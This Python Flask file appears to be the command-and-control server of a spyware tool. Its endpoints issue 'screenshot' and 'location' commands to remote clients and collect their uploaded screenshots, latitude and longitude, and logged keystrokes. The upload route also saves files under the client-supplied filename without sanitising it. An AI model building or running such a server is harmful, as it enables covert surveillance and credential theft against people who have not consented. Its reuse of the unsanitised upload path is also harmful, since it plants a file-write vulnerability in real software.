from flask import Flask, request
import os

app = Flask(__name__)

@app.route('/screenshot', methods=['GET'])
def command():
    # Change this to 'screenshot', 'location', or '' to simulate commands
    return 'screenshot'  # or 'location' or ''

@app.route('/upload', methods=['POST'])
def upload():
    file = request.files['file']
    save_path = os.path.join(os.getcwd(), f"received_{file.filename}")
    file.save(save_path)
    return 'Screenshot received', 200

@app.route('/log', methods=['POST'])
def log():
    lat = request.form.get('lat')
    lon = request.form.get('lon')
    print(f"Location received: {lat}, {lon}")
    return 'Location received', 200

@app.route('/logkeys', methods=['POST'])
def logkeys():
    logs = request.form.get('logs')
    print(f"Keystrokes received: {logs}")
    return 'Logs received', 200

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port)
